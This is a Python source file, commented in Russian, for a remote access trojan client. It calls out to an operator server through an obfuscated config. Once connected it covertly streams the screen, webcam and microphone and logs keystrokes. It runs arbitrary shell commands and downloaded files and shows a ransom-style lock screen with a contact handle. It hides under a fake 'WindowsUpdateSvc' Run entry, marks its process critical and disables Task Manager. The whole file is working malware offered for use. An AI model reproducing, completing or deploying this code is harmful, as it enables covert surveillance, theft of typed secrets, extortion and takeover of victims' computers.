import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, webbrowser, collections, tempfile
import platform, getpass, shutil, re, random, io, queue
from concurrent.futures import ThreadPoolExecutor

try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None
try: import psutil
except ImportError: psutil = None
try: import tkinter as tk
except ImportError: HAVE_TK = False
else: HAVE_TK = True
try: import keyboard
except ImportError: keyboard = None

# --- КОНФИГ ---
CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except: return None

cfg = get_config()
if not cfg: sys.exit(1)

SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "")
CLIENT_ID = cfg.get("client_id", socket.gethostname().replace(" ", "_").lower())

# --- СОСТОЯНИЕ ---
ws_conn = None
ws_loop = None
ws_lock = threading.Lock()
_send_queue = queue.Queue(maxsize=300)

_stream_stop_event = threading.Event()
_mic_stop_event = threading.Event()
_cam_stop_event = threading.Event()

_kl_running = False
_kl_hook = None
_kl_buffer = collections.deque(maxlen=5000)

# --- ОТПРАВКА ---
def _ensure_sender():
    if not hasattr(_ensure_sender, "thread") or not _ensure_sender.thread.is_alive():
        t = threading.Thread(target=_sender_loop, daemon=True)
        t.start()
        _ensure_sender.thread = t

def _sender_loop():
    while True:
        try: kind, payload = _send_queue.get(timeout=1.0)
        except queue.Empty: continue
        with ws_lock:
            conn, loop = ws_conn, ws_loop
        if not conn or not loop or not loop.is_running(): continue
        try:
            asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
        except: pass

def send_ws_json(payload):
    _ensure_sender()
    try: data = json.dumps(payload, ensure_ascii=False)
    except: return
    try: _send_queue.put_nowait(("txt", data))
    except queue.Full:
        for _ in range(50):
            try: _send_queue.get_nowait()
            except: break
        try: _send_queue.put_nowait(("txt", data))
        except: pass

def send_ws_bin_direct(payload):
    with ws_lock:
        conn, loop = ws_conn, ws_loop
    if not conn or not loop or not loop.is_running(): return False
    try:
        asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
        return True
    except: return False

# --- СТРИМИНГ ---
def stream_screen(fps=30, quality=80, maxw=1280):
    if not cv2 or not np: return
    try: import mss
    except ImportError: return
    _stream_stop_event.clear()
    try:
        with mss.mss() as sct:
            mon = sct.monitors[1]
            interval = 1.0 / max(1, fps)
            while not _stream_stop_event.is_set():
                t0 = time.time()
                img = np.array(sct.grab(mon))
                if img.shape[1] > maxw:
                    r = maxw / img.shape[1]
                    img = cv2.resize(img, (maxw, int(img.shape[0] * r)), interpolation=cv2.INTER_AREA)
                ok, buf = cv2.imencode(".jpg", img, [int(cv2.IMWRITE_JPEG_QUALITY), quality])
                if ok:
                    send_ws_bin_direct(b"SCREEN:" + buf.tobytes())
                dt = time.time() - t0
                if interval - dt > 0: time.sleep(interval - dt)
    except: pass

def stream_webcam():
    if not cv2: return
    _cam_stop_event.clear()
    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    if not cap.isOpened(): cap = cv2.VideoCapture(0)
    if not cap.isOpened(): return
    cap.set(cv2.CAP_PROP_FRAME_WIDTH, 480)
    cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)
    cap.set(cv2.CAP_PROP_FPS, 15)
    try:
        while not _cam_stop_event.is_set():
            ret, frame = cap.read()
            if not ret: time.sleep(0.05); continue
            ok, buf = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 60])
            if ok: send_ws_bin_direct(b"WEBCAM:" + buf.tobytes())
            time.sleep(0.05)
    except: pass
    finally: cap.release()

def stream_mic():
    if sd is None: return
    _mic_stop_event.clear()
    def callback(indata, frames, time_info, status):
        if _mic_stop_event.is_set(): return
        try: send_ws_bin_direct(b"MIC:" + indata.tobytes())
        except: pass
    try:
        with sd.InputStream(channels=1, samplerate=8000, dtype="int16", callback=callback, blocksize=1024, latency='low'):
            while not _mic_stop_event.is_set(): time.sleep(0.1)
    except: pass

# --- ЭФФЕКТЫ ---
def effect_shake(duration=5):
    if sys.platform != "win32": return
    def _shake():
        try:
            hwnds = []
            EnumProc = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
            def cb(hwnd, _):
                if ctypes.windll.user32.IsWindowVisible(hwnd): hwnds.append(hwnd)
                return True
            ctypes.windll.user32.EnumWindows(EnumProc(cb), 0)
            end = time.time() + int(duration)
            while time.time() < end:
                for hwnd in hwnds[:30]:
                    rect = ctypes.wintypes.RECT()
                    ctypes.windll.user32.GetWindowRect(hwnd, ctypes.byref(rect))
                    ctypes.windll.user32.MoveWindow(hwnd, rect.left + random.randint(-15, 15), rect.top + random.randint(-15, 15), rect.right - rect.left, rect.bottom - rect.top, True)
                time.sleep(0.1)
        except: pass
    threading.Thread(target=_shake, daemon=True).start()

def effect_invert(duration=5):
    if sys.platform != "win32": return
    def _invert():
        try:
            hdc = ctypes.windll.user32.GetDC(0)
            ctypes.windll.gdi32.SetROP2(hdc, 6)
            sw = ctypes.windll.user32.GetSystemMetrics(0)
            sh = ctypes.windll.user32.GetSystemMetrics(1)
            ctypes.windll.gdi32.Rectangle(hdc, 0, 0, sw, sh)
            time.sleep(int(duration))
            ctypes.windll.user32.ReleaseDC(0, hdc)
        except: pass
    threading.Thread(target=_invert, daemon=True).start()

def effect_monitor_off(duration=5):
    if sys.platform != "win32": return
    def _off():
        try:
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
            time.sleep(int(duration))
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, -1)
        except: pass
    threading.Thread(target=_off, daemon=True).start()

def effect_bsod(duration=5):
    if not HAVE_TK: return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="#0078D7")
            tk.Label(root, text=":(", font=("Segoe UI", 100, "bold"), fg="white", bg="#0078D7").pack(pady=(60, 20))
            tk.Label(root, text="Твой ПК столкнулся с проблемой и будет перезагружен.", font=("Segoe UI", 22), fg="white", bg="#0078D7", wraplength=800).pack(pady=10)
            root.after(int(duration) * 1000, root.destroy)
            root.mainloop()
        except: pass
    threading.Thread(target=_show, daemon=True).start()

def run_screamer():
    if not HAVE_TK: return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="black")
            tk.Label(root, text="БУ!", fg="white", bg="black", font=("Arial", 200, "bold")).pack(expand=True)
            root.after(3000, root.destroy)
            root.mainloop()
        except: pass
    threading.Thread(target=_show, daemon=True).start()

# --- ВИНЛОКЕР ---
REAPER_ASCII = """
           ;::::;
           ;::::; :;
         ;:::::'   :;
        ;:::::;     ;.
       ,:::::'       ;           OOO\\
       ::::::;       ;          OOOOO\\
       ;:::::;       ;         OOOOOOOO
      ,;::::::;     ;'         / OOOOOOO
    ;:::::::::`. ,,,;.        /  / DOOOOOO
  .';:::::::::::::::::;,     /  /     DOOOO
,::::::;::::::;;;;::::;,   /  /        DOOO
;`::::::`'::::::;;;::::: ,#/  /          DOOO
:`:::::::`;::::::;;::: ;::#  /            DOOO
::`:::::::`;:::::::: ;::::# /              DOO
"""

def run_locker(password, text, tg_contact):
    if not HAVE_TK: return
    unlocked = threading.Event()
    root = tk.Tk()
    root.title("LOCKER")
    root.configure(bg="#000000")
    root.attributes("-fullscreen", True)
    root.attributes("-topmost", True)
    def block_close(event=None):
        if not unlocked.is_set():
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            return "break"
    root.protocol("WM_DELETE_WINDOW", block_close)
    root.bind("<Alt-F4>", block_close)
    frame = tk.Frame(root, bg="#000000")
    frame.place(relx=0.5, rely=0.5, anchor="center")
    tk.Label(frame, text="!!! ВНИМАНИЕ !!!", font=("Impact", 40, "bold"), fg="red", bg="#000000").pack(pady=(0, 20))
    reaper_label = tk.Label(frame, text=REAPER_ASCII, font=("Consolas", 10), fg="#ffffff", bg="#000000", justify="left")
    reaper_label.pack(pady=(0, 20))
    tk.Label(frame, text=text, font=("Consolas", 14, "bold"), fg="#ff3333", bg="#000000", justify="left", wraplength=900).pack(pady=(0, 20))
    entry = tk.Entry(frame, font=("Consolas", 18, "bold"), width=30, justify="center", bg="#0a0a0a", fg="#ff0000", insertbackground="#ff0000", relief="flat", bd=10)
    entry.pack(pady=(0, 20))
    tk.Label(frame, text=f"Контакт: {tg_contact}", fg="#777777", bg="#000000", font=("Consolas", 14, "bold")).pack(pady=10)
    def check(_=None):
        if entry.get().strip() == password:
            unlocked.set()
            root.destroy()
        else: entry.delete(0, tk.END)
    entry.bind("<Return>", check)
    root.bind("<Return>", check)
    root.mainloop()

def unlock_locker():
    try:
        if _locker_window: _locker_window.destroy()
    except: pass

# --- ЗАЩИТА ---
def make_critical():
    if sys.platform != "win32": return
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] процесс помечен критическим."})
    except: pass

def disable_taskmgr():
    if not winreg: return
    try:
        k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер отключён."})
    except: pass

def enable_taskmgr():
    if not winreg: return
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер разблокирован."})
    except: pass

def kill_rat():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WindowsUpdateSvc")
            winreg.CloseKey(k)
    except: pass
    os._exit(0)

# --- СИСТЕМА ---
def sys_info(cmd):
    if not psutil: return
    try:
        if cmd == "sys_system":
            send_ws_json({"type": "log", "text": f"OS: {platform.system()} {platform.release()}\nCPU: {platform.processor()}\nRAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB"})
        elif cmd == "sys_cpu":
            send_ws_json({"type": "log", "text": f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"})
        elif cmd == "sys_disks":
            info = "\n".join(f"{p.device} {p.fstype} {round(p.usage.total / (1024**3), 2)}GB" for p in psutil.disk_partitions() if p.fstype)
            send_ws_json({"type": "log", "text": info or "нет дисков"})
        elif cmd == "sys_procs":
            procs = []
            for p in psutil.process_iter(["pid", "name"]):
                try: procs.append({"pid": p.info["pid"], "name": p.info["name"]})
                except: pass
            send_ws_json({"type": "proc_list", "procs": procs})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"Ошибка: {e}"})

def kill_proc(pid):
    try:
        if psutil: psutil.Process(int(pid)).kill()
    except: pass

def run_file_b64(filename, b64data):
    try:
        path = os.path.join(tempfile.gettempdir(), filename)
        with open(path, "wb") as f: f.write(base64.b64decode(b64data))
        os.startfile(path)
        send_ws_json({"type": "log", "text": f"[FILE] запущен: {filename}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[FILE] ошибка: {e}"})

# --- КЕЙЛОГГЕР ---
def start_keylogger():
    global _kl_running, _kl_hook
    if keyboard is None: return
    if _kl_running: return
    _kl_running = True
    def _on_key(event):
        if not _kl_running: return
        try:
            _kl_buffer.append(event.name)
            if event.name in ("space", "enter", "tab"): _kl_buffer.append(" ")
        except: pass
    try:
        _kl_hook = keyboard.on_press(_on_key, suppress=False)
        send_ws_json({"type": "log", "text": "[KL] запущен."})
    except Exception as e:
        _kl_running = False

def stop_keylogger():
    global _kl_running, _kl_hook
    if not _kl_running: return
    _kl_running = False
    if _kl_hook and keyboard:
        try: keyboard.unhook(_kl_hook)
        except: pass
    _kl_hook = None
    _kl_buffer.clear()
    send_ws_json({"type": "log", "text": "[KL] остановлен."})

def kl_flush_worker():
    global _kl_buffer
    while True:
        time.sleep(1.0)
        if not _kl_running: continue
        if _kl_buffer:
            try:
                text = "".join(_kl_buffer)
                _kl_buffer.clear()
                send_ws_json({"type": "log", "text": f"[KL] {text}"})
            except: pass

threading.Thread(target=kl_flush_worker, daemon=True).start()

# --- КОМАНДЫ ---
def _run_cmd_shell(cmd):
    try:
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        full = f'chcp 65001>nul & {cmd}'
        r = subprocess.check_output(full, shell=True, stderr=subprocess.STDOUT, timeout=15, creationflags=flags)
        send_ws_json({"type": "log", "text": r.decode("utf-8", errors="replace")})
    except: pass

def handle_command(cmd):
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream":
        p = args.split()
        fps = int(p[0]) if len(p) > 0 and p[0].isdigit() else 30
        qual = int(p[1]) if len(p) > 1 and p[1].isdigit() else 80
        maxw = int(p[2]) if len(p) > 2 and p[2].isdigit() else 1280
        _stream_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_screen, args=(fps, qual, maxw), daemon=True).start()
    elif name == "stop_stream": _stream_stop_event.set()
    elif name == "start_mic":
        _mic_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": _mic_stop_event.set()
    elif name == "webcam_on":
        _cam_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_webcam, daemon=True).start()
    elif name == "webcam_off": _cam_stop_event.set()

    elif name == "effect_shake": effect_shake(int(args) if args.isdigit() else 5)
    elif name == "effect_invert": effect_invert(int(args) if args.isdigit() else 5)
    elif name == "effect_monitor": effect_monitor_off(int(args) if args.isdigit() else 5)
    elif name == "bsod": effect_bsod(int(args) if args.isdigit() else 5)
    elif name == "prank_screamer": run_screamer()

    elif name == "lock_pc":
        seg = args.split("|||", 2)
        pwd = seg[0].strip() if len(seg) > 0 else "123"
        txt = seg[1] if len(seg) > 1 else "Заблокировано"
        tg = seg[2] if len(seg) > 2 else "@contact"
        threading.Thread(target=run_locker, args=(pwd, txt, tg), daemon=True).start()
    elif name == "unlock_pc": unlock_locker()

    elif name == "make_critical": make_critical()
    elif name == "disable_taskmgr": disable_taskmgr()
    elif name == "enable_taskmgr": enable_taskmgr()
    elif name == "kill_rat": kill_rat()
    elif name == "kill_client": os._exit(0)

    elif name == "kl_start": start_keylogger()
    elif name == "kl_stop": stop_keylogger()
    elif name == "kl_clear": _kl_buffer.clear(); send_ws_json({"type": "log", "text": "[KL] буфер очищен."})

    elif name.startswith("sys_"): sys_info(name)
    elif name == "kill_proc": kill_proc(args)

    elif name == "run_file_b64":
        if "|||" in args:
            filename, b64 = args.split("|||", 1)
            threading.Thread(target=run_file_b64, args=(filename, b64), daemon=True).start()
    else: threading.Thread(target=_run_cmd_shell, args=(cmd,), daemon=True).start()

# --- СОЕДИНЕНИЕ ---
async def connect():
    global ws_conn, ws_loop
    ws_loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    ssl_ctx = ssl._create_unverified_context() if url.startswith("wss") else None
    while True:
        try:
            async with websockets.connect(
                url, 
                max_size=200 * 1024 * 1024, 
                ssl=ssl_ctx, 
                ping_interval=20, 
                ping_timeout=20,
                close_timeout=5,
                compression=None # Отключаем сжатие, чтобы не лагало
            ) as ws:
                try:
                    sock = ws.transport.get_extra_info('socket')
                    if sock: sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except: pass

                ws_conn = ws
                send_ws_json({"type": "log", "text": f"[AGENT] подключён как {CLIENT_ID}"})
                
                asyncio.create_task(ws_sender_task(ws))

                async for msg in ws:
                    if isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d: threading.Thread(target=handle_command, args=(d["cmd"],), daemon=True).start()
                        except: pass
        except: pass
        finally: ws_conn = None
        await asyncio.sleep(3)

async def ws_sender_task(ws):
    while True:
        try:
            kind, payload = await asyncio.to_thread(_send_queue.get, timeout=1.0)
        except Exception:
            continue
        try:
            await ws.send(payload)
        except:
            break

if __name__ == "__main__":
    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True: time.sleep(3600)
